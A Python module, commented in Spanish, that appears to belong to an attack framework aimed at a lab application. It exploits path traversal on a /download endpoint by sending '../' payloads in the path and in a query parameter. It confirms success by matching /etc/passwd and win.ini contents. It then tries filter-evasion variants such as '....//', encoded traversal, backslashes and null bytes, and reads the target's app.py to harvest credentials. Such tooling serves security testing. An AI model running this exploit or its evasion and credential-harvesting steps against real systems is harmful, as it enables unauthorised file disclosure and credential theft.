"""Path traversal en /download: la ruta se arma concatenando el nombre.

Deteccion: se busca contenido inequivoco de archivos del sistema
(`root:x:` de /etc/passwd, secciones de win.ini). Se prueban la ruta y
el query param porque Flask colapsa `..` en el path.

Tras confirmar, `exploit.path_impact` intenta leer el codigo de la propia
aplicacion: /etc/passwd demuestra la falla, pero el `app.py` del objetivo
demuestra el impacto, porque de ahi salen las credenciales.
"""
from attacks import exploit
from attacks.mutations import mutate

KEY = "path"
SHARED_SESSION = False

# Marcadores que no aparecen en una respuesta normal del lab.
_SYSTEM_MARKERS = (
    ("root:x:", "passwd"), ("root:!", "passwd"),
    ("[fonts]", "win.ini"), ("[extensions]", "win.ini"),
    ("[mci extensions]", "win.ini"),
)


def _matched(text: str):
    tlow = (text or "").lower()
    for marker, label in _SYSTEM_MARKERS:
        if marker in text or marker in tlow:
            return label
    return None


def run(attacker):
    attacker._start_clock()
    payloads = attacker.payloads(KEY)
    base = f"{attacker.base_url}/download/"

    def _attempts(candidates):
        for p in candidates:
            yield f"{base}{p}", p
            yield f"{base}?file={p}", p

    def _probe(candidates, via):
        for url, payload in _attempts(candidates):
            r = attacker._get(url)
            if r is None:
                continue
            label = _matched(r.text or "")
            if not label:
                continue
            result = attacker._ok(
                KEY, url, payload=payload,
                snippet=(r.text or "")[:200],
                description="Lectura de archivos del sistema via ../",
                evidence={"http_status": r.status_code,
                          "matched": label, "via": via},
            )
            return exploit.attach(result, exploit.path_impact(attacker))
        return None

    hit = _probe(payloads, "payload directo")
    if hit is not None:
        return hit

    # Segunda ola: `....//`, traversal codificado, backslash y null byte.
    # Cada variante existe contra un filtro concreto (ver mutations.py).
    if not getattr(attacker, "fast", False):
        variants = []
        for p in payloads:
            variants.extend(mutate(p, "path"))
        hit = _probe(variants, "evasion")
        if hit is not None:
            return hit

    return attacker._fail(KEY, base, payload=payloads[0])
